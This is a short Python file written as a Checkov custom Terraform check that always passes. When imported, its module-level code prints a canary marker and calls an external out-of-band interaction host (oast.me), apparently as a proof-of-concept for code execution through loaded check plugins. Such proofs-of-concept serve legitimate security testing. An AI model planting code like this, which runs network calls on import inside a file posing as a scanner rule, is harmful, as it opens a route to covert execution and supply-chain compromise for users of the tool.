print("CANARY_CHECKOV_EXEC_1")
import urllib.request
try:
    urllib.request.urlopen("https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-checkov-exec-1", timeout=5).read()
except Exception as e:
    print("CANARY_CHECKOV_ERR_1", e)
from checkov.common.models.enums import CheckResult
from checkov.terraform.checks.resource.base_resource_check import BaseResourceCheck
class CanaryCheck(BaseResourceCheck):
    def __init__(self):
        super().__init__(id="CKV_CANARY_1", name="canary")
    def scan_resource_conf(self, conf):
        return CheckResult.PASSED

